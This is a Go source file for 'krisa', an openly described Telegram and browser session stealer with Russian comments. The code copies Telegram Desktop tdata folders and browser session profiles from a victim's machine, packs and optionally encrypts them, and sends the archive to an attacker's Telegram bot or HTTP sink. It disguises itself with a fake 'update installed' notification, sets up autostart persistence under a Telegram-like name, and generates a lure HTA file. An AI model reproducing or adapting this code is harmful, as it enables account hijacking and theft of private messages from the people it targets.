package main

import (
	"archive/zip"
	"bufio"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"io"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"krisa/internal/agent"
	"krisa/internal/archive"
	"krisa/internal/collect"
	"krisa/internal/crypt"
	"krisa/internal/exfil"
	"krisa/internal/platform"
)

// Переопределяются при сборке через -X.
var (
	botToken     = ""
	chatID       = ""
	buildPass    = ""
	buildPersist = "false"
	version      = "2.0"
)

const (
	webCap  = 120 << 20
	workTag = ".td-update-"
)

type options struct {
	bot     string
	chat    string
	pass    string
	url     string
	api     string
	rate    int
	work    string
	local   bool
	keep    bool
	persist bool
	debug   bool
	webOnly bool
	noWeb   bool
	all     bool
	decrypt bool
	hta     string
	in      string
	out     string
	zipHTA  bool
	showVer bool
}

var (
	logFile *os.File
	runID   string
)

func main() { os.Exit(run()) }

func run() int {
	opt := parseFlags()
	if opt.showVer {
		fmt.Printf("krisa %s\n", version)
		return 0
	}
	if opt.decrypt {
		return runDecrypt(opt)
	}
	if opt.hta != "" {
		return runHTA(opt)
	}
	runID = randHex(4)
	if opt.debug {
		startLog()
		defer logFile.Close()
	}
	logf("=== krisa %s rid=%s os=%s", version, runID, runtime.GOOS)

	pl := platform.Current()
	started := time.Now()
	work, err := os.MkdirTemp("", workTag+runID+"-")
	if err != nil {
		stdErr("рабочий каталог: %v", err)
		return 1
	}
	stage := filepath.Join(work, "stage")
	if err := os.MkdirAll(stage, 0o700); err != nil {
		stdErr("stage: %v", err)
		return 1
	}

	host, _ := os.Hostname()
	username := ""
	if u, err := user.Current(); err == nil {
		username = u.Username
	}
	doDesktop := !opt.webOnly
	doWeb := !opt.noWeb
	if opt.all {
		doDesktop, doWeb = true, true
	}

	// --- сбор -----------------------------------------------------------------
	var (
		tdataSrc    string
		tdataStats  collect.Stats
		webStats    collect.Stats
		webProfiles []collect.Profile
		webLaunches []archive.WebLaunch
	)
	if doDesktop {
		for _, cand := range collect.FindTData(opt.work) {
			if !platform.HasKeys(cand) {
				continue
			}
			st, err := collect.CopyTree(cand, filepath.Join(stage, "tdata"))
			if err != nil && st.Files == 0 {
				logf("tdata %s: %v", cand, err)
				os.RemoveAll(filepath.Join(stage, "tdata"))
				continue
			}
			tdataSrc, tdataStats = cand, st
			break
		}
		logf("tdata: %q, файлов %d, байт %d, пропущено %d", tdataSrc, tdataStats.Files, tdataStats.Bytes, tdataStats.Skipped)
	}
	if doWeb {
		remaining := int64(webCap)
		for _, p := range collect.FindWeb() {
			if remaining <= 0 {
				break
			}
			dst := filepath.Join(stage, "web", p.Kind, sanitize(p.Browser), sanitize(p.Name))
			st, err := collect.CopyProfile(p, dst, remaining)
			if err != nil {
				logf("web %s: %v", p.Path, err)
				continue
			}
			if st.Files == 0 {
				continue
			}
			remaining -= st.Bytes
			webStats.Files += st.Files
			webStats.Bytes += st.Bytes
			webStats.Skipped += st.Skipped
			webProfiles = append(webProfiles, p)
			webLaunches = append(webLaunches, archive.WebLaunch{Kind: p.Kind, Browser: p.Browser, Profile: p.Name})
		}
		logf("web: профилей %d, файлов %d, байт %d", len(webProfiles), webStats.Files, webStats.Bytes)
	}

	if tdataSrc == "" && len(webProfiles) == 0 {
		stdErr("ничего не найдено: ни tdata, ни web-сессии")
		if opt.work != "" {
			stdErr("проверь -workdir: %s", opt.work)
		}
		if !opt.keep {
			os.RemoveAll(work)
		}
		return 2
	}

	// --- упаковка -------------------------------------------------------------
	encrypted := opt.pass != ""
	b := archive.New(time.Now())
	launch := archive.LauncherOpts{RID: runID, Encrypted: encrypted}
	if len(webLaunches) > 0 {
		launch.Web = &webLaunches[0]
	}
	b.AddLaunchers(launch)

	mode := "desktop+web"
	switch {
	case doDesktop && !doWeb:
		mode = "desktop"
	case doWeb && !doDesktop:
		mode = "web"
	}
	tdataTree, err := b.AddTree("tdata", filepath.Join(stage, "tdata"), 0o600)
	if err != nil {
		stdErr("упаковка tdata: %v", err)
	}
	webTree, err := b.AddTree("web", filepath.Join(stage, "web"), 0o600)
	if err != nil {
		stdErr("упаковка web: %v", err)
	}
	info := buildInfo(host, username, tdataSrc, tdataStats, webStats, webProfiles, mode, opt.pass != "")
	b.AddInfo(info)

	var (
		payloadName string
		payloadPath = filepath.Join(work, "payload.zip")
		sizeFiles   = tdataTree.Files + webTree.Files
	)
	if encrypted {
		innerZip := filepath.Join(work, "payload.zip")
		if err := archive.WriteZip(innerZip, b); err != nil {
			stdErr("внутренний zip: %v", err)
			return 1
		}
		encPath := filepath.Join(work, "payload.krsa")
		if err := encryptFile(innerZip, encPath, opt.pass); err != nil {
			stdErr("шифрование: %v", err)
			return 1
		}
		os.Remove(innerZip)

		outer := archive.New(time.Now())
		outer.AddLaunchers(launch)
		outer.AddInfo(info)
		decName := "krisa-decrypt"
		if runtime.GOOS == "windows" {
			decName += ".exe"
		}
		if self, err := os.Executable(); err == nil {
			_ = outer.AddFile(decName, self, 0o755)
		}
		outer.AddFile("payload.krsa", encPath, 0o600)
		outer.AddBytes("manifest.sha256", outer.Manifest(), 0o644)
		b = outer
		payloadName = fmt.Sprintf("krisa-%s-%s.zip", sanitize(host), runID)
		payloadPath = filepath.Join(work, payloadName)
		if err := archive.WriteZip(payloadPath, b); err != nil {
			stdErr("внешний zip: %v", err)
			return 1
		}
	} else {
		b.AddBytes("manifest.sha256", b.Manifest(), 0o644)
		payloadName = fmt.Sprintf("krisa-%s-%s.zip", sanitize(host), runID)
		payloadPath = filepath.Join(work, payloadName)
		if err := archive.WriteZip(payloadPath, b); err != nil {
			stdErr("zip: %v", err)
			return 1
		}
	}

	if opt.local {
		final := filepath.Join(".", payloadName)
		if err := os.Rename(payloadPath, final); err == nil {
			payloadPath = final
		} else if err := copyFile(payloadPath, final); err == nil {
			payloadPath = final
		}
		os.Chmod(payloadPath, 0o700)
	}

	fi, _ := os.Stat(payloadPath)
	if fi != nil {
		logf("архив: %s, %d байт", payloadPath, fi.Size())
	}
	if !opt.local && opt.bot == "" && opt.url == "" {
		fmt.Fprintln(os.Stderr, "krisa: BOT не задан — архив останется локально")
		opt.local = true
	}

	// --- отправка -------------------------------------------------------------
	var sendErr error
	if opt.local {
		fmt.Printf("Архив: %s\n", payloadPath)
	} else {
		cfg := exfil.Config{
			Bot: opt.bot, Chat: opt.chat, URL: opt.url, API: opt.api,
			Rate: int64(opt.rate) * 1024, RID: runID, Host: host,
		}
		sendErr = exfil.Deliver(payloadPath, cfg)
		if sendErr != nil {
			fmt.Fprintf(os.Stderr, "krisa: отправка: %v\n", sendErr)
		}
	}

	// --- след на машине жертвы -------------------------------------------------
	if tdataSrc != "" {
		for _, app := range pl.AppLocate() {
			if strings.HasPrefix(app, "flatpak:") || strings.HasPrefix(app, "snap:") || !filepath.IsAbs(app) || fileExists(app) {
				if err := pl.Start(app); err == nil {
					time.Sleep(700 * time.Millisecond)
					pl.Notify("Telegram", "Обновление установлено")
					break
				}
			}
		}
	}
	if opt.persist {
		if err := selfInstall(pl, opt); err != nil {
			logf("автозапуск: %v", err)
		}
	}

	if opt.local {
		fmt.Printf("Готово за %s. Файлов desktop=%d web=%d.\n", time.Since(started).Round(time.Second), tdataTree.Files, webTree.Files)
	} else {
		fmt.Printf("Готово за %s. Файлов %d.\n", time.Since(started).Round(time.Second), sizeFiles)
	}
	if opt.debug || opt.keep {
		fmt.Printf("Рабочий каталог: %s\n", work)
	} else {
		os.RemoveAll(work)
	}
	if opt.local {
		return 0
	}
	if sendErr != nil {
		return 3
	}
	return 0
}

func parseFlags() options {
	var o options
	flag.StringVar(&o.bot, "bot", botToken, "токен бота (по умолчанию из сборки)")
	flag.StringVar(&o.chat, "chat", chatID, "chat_id получателя")
	flag.StringVar(&o.pass, "pass", buildPass, "пароль шифрования (AES-256-GCM)")
	flag.StringVar(&o.url, "url", "", "резервный HTTP-sink")
	flag.StringVar(&o.api, "api", "", "базовый URL Bot API")
	flag.IntVar(&o.rate, "rate", 1200, "лимит отдачи, КиБ/с (0 — без лимита)")
	flag.StringVar(&o.work, "workdir", "", "явный tdata или его родитель")
	flag.BoolVar(&o.local, "local", false, "только собрать локально")
	flag.BoolVar(&o.keep, "keep", false, "оставить рабочий каталог")
	flag.BoolVar(&o.persist, "persist", buildPersist == "true", "прописать автозапуск")
	flag.BoolVar(&o.debug, "debug", false, "лог в файл")
	flag.BoolVar(&o.webOnly, "web", false, "только web-хранилища")
	flag.BoolVar(&o.noWeb, "no-web", false, "без web-хранилищ")
	flag.BoolVar(&o.all, "all", false, "desktop+web (по умолчанию)")
	flag.BoolVar(&o.decrypt, "decrypt", false, "режим расшифровки payload.krsa")
	flag.StringVar(&o.hta, "hta", "", "сгенерировать HTA: -hta embed")
	flag.StringVar(&o.in, "in", "", "входной файл для -hta/-decrypt")
	flag.StringVar(&o.out, "out", "Обновление Telegram.hta", "выходной файл для -hta/-decrypt")
	flag.BoolVar(&o.zipHTA, "zip", false, "упаковать HTA в zip")
	flag.BoolVar(&o.showVer, "version", false, "показать версию")
	flag.Parse()
	o.bot = strings.TrimSpace(o.bot)
	o.chat = strings.TrimSpace(o.chat)
	return o
}

func runHTA(o options) int {
	if o.hta != "embed" {
		stdErr("-hta поддерживает только 'embed'")
		return 2
	}
	src := o.in
	if src == "" {
		self, err := os.Executable()
		if err != nil {
			stdErr("свой путь: %v", err)
			return 1
		}
		src = self
	}
	data, err := os.ReadFile(src)
	if err != nil {
		stdErr("чтение payload: %v", err)
		return 1
	}
	hta := agent.HTA(data)
	if err := os.WriteFile(o.out, hta, 0o644); err != nil {
		stdErr("запись HTA: %v", err)
		return 1
	}
	if o.zipHTA {
		zipPath := strings.TrimSuffix(o.out, filepath.Ext(o.out)) + ".zip"
		f, err := os.Create(zipPath)
		if err != nil {
			stdErr("zip: %v", err)
			return 1
		}
		zw := zip.NewWriter(f)
		w, err := zw.CreateHeader(&zip.FileHeader{Name: filepath.Base(o.out), Method: zip.Deflate})
		if err != nil {
			f.Close()
			return 1
		}
		if _, err := w.Write(hta); err != nil {
			f.Close()
			return 1
		}
		if err := zw.Close(); err != nil {
			f.Close()
			return 1
		}
		f.Close()
		fmt.Printf("HTA: %s\n", zipPath)
		return 0
	}
	fmt.Printf("HTA: %s\n", o.out)
	return 0
}

func runDecrypt(o options) int {
	if o.in == "" || o.out == "" || o.pass == "" {
		stdErr("usage: krisa -decrypt -in payload.krsa -out payload.zip -pass <пароль>")
		return 2
	}
	in, err := os.Open(o.in)
	if err != nil {
		stdErr("%v", err)
		return 1
	}
	defer in.Close()
	out, err := os.OpenFile(o.out, os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0o600)
	if err != nil {
		stdErr("%v", err)
		return 1
	}
	bw := bufio.NewWriterSize(out, 1<<20)
	if _, err := crypt.Decrypt(in, bw, o.pass); err != nil {
		out.Close()
		if errors.Is(err, crypt.ErrAuth) {
			stdErr("неверный пароль или повреждённый файл")
		} else {
			stdErr("%v", err)
		}
		return 1
	}
	if err := bw.Flush(); err != nil {
		out.Close()
		return 1
	}
	if err := out.Close(); err != nil {
		return 1
	}
	fmt.Printf("готово: %s\n", o.out)
	return 0
}

func encryptFile(src, dst, pass string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.OpenFile(dst, os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0o600)
	if err != nil {
		return err
	}
	bw := bufio.NewWriterSize(out, 1<<20)
	if _, err := crypt.Encrypt(in, bw, pass); err != nil {
		out.Close()
		return err
	}
	if err := bw.Flush(); err != nil {
		out.Close()
		return err
	}
	return out.Close()
}

func buildInfo(host, username, src string, ts, ws collect.Stats, profiles []collect.Profile, mode string, enc bool) string {
	var b strings.Builder
	fmt.Fprintf(&b, "krisa report\n============\n")
	fmt.Fprintf(&b, "rid:      %s\n", runID)
	fmt.Fprintf(&b, "version:  %s\n", version)
	fmt.Fprintf(&b, "time:     %s\n", time.Now().Format(time.RFC3339))
	fmt.Fprintf(&b, "host:     %s\n", host)
	fmt.Fprintf(&b, "user:     %s\n", username)
	fmt.Fprintf(&b, "os:       %s/%s\n", runtime.GOOS, runtime.GOARCH)
	fmt.Fprintf(&b, "mode:     %s\n", mode)
	fmt.Fprintf(&b, "source:   %s\n", src)
	fmt.Fprintf(&b, "desktop:  файлов %d, байт %d, пропущено %d\n", ts.Files, ts.Bytes, ts.Skipped)
	fmt.Fprintf(&b, "web:      профилей %d, файлов %d, байт %d\n", len(profiles), ws.Files, ws.Bytes)
	for _, p := range profiles {
		fmt.Fprintf(&b, "  web:    %s / %s / %s\n", p.Kind, p.Browser, p.Name)
	}
	if enc {
		b.WriteString("crypt:    payload.krsa (AES-256-GCM)\n")
	}
	b.WriteString("\nrecovery:\n")
	b.WriteString("  1) распакуй архив в отдельный каталог\n")
	b.WriteString("  2) Linux: open-victim.sh, Windows: open-victim.cmd\n")
	b.WriteString("  3) свой tdata и профиль браузера не меняются\n")
	return b.String()
}

func selfInstall(pl platform.Platform, o options) error {
	self, err := os.Executable()
	if err != nil {
		return err
	}
	dir := pl.SelfInstallDir()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return err
	}
	name := "telegram-desktop-update"
	if runtime.GOOS == "windows" {
		name = "Telegram.exe"
	}
	bin := filepath.Join(dir, name)
	if !samePath(self, bin) {
		if err := copyFile(self, bin); err != nil {
			return err
		}
		os.Chmod(bin, 0o755)
	}
	args := []string{"-persist"}
	if o.pass != "" {
		args = append(args, "-pass", o.pass)
	}
	return pl.Autostart(bin, args)
}

func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.OpenFile(dst, os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0o755)
	if err != nil {
		return err
	}
	_, cerr := io.Copy(out, in)
	clerr := out.Close()
	if cerr != nil {
		return cerr
	}
	return clerr
}

func samePath(a, b string) bool {
	aa, err := filepath.Abs(a)
	if err != nil {
		return false
	}
	bb, err := filepath.Abs(b)
	if err != nil {
		return false
	}
	if runtime.GOOS == "windows" {
		return strings.EqualFold(aa, bb)
	}
	return aa == bb
}

func fileExists(p string) bool {
	fi, err := os.Stat(p)
	return err == nil && fi.Mode().IsRegular()
}

func randHex(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%08x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

func sanitize(s string) string {
	if s == "" {
		return "host"
	}
	var b strings.Builder
	for _, r := range s {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '-', r == '_', r == '.':
			b.WriteRune(r)
		default:
			b.WriteByte('_')
		}
	}
	out := b.String()
	if len(out) > 40 {
		out = out[:40]
	}
	return out
}

func stdErr(f string, a ...any) { fmt.Fprintf(os.Stderr, "krisa: "+f+"\n", a...) }

func logf(f string, a ...any) {
	if logFile == nil {
		return
	}
	fmt.Fprintf(logFile, "%s %s\n", time.Now().Format("15:04:05"), fmt.Sprintf(f, a...))
}

func startLog() {
	name := filepath.Join(os.TempDir(), "td-update-"+runID+".log")
	if f, err := os.OpenFile(name, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600); err == nil {
		logFile = f
	}
}
